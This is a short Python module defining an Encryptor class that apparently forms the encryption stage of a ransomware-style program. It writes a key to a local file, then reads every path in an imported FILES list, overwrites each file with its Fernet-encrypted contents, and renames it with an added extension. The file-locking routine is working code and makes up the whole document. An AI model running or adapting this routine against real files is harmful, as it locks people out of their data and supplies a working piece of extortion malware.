from pathlib import Path
from .._core.constants import *
from cryptography.fernet import Fernet


class Encryptor:

  @staticmethod
  def encryptFiles():
    with open("encKey.key", "wb") as encKey:
      encKey.write(KEY)

    for file in FILES:
      filePath = Path(file)

      contents = filePath.read_bytes()
      encryptedContents = Fernet(KEY).encrypt(contents)
      filePath.write_bytes(encryptedContents)

      newFile = filePath.with_name(filePath.name + EXT)
      filePath.rename(newFile)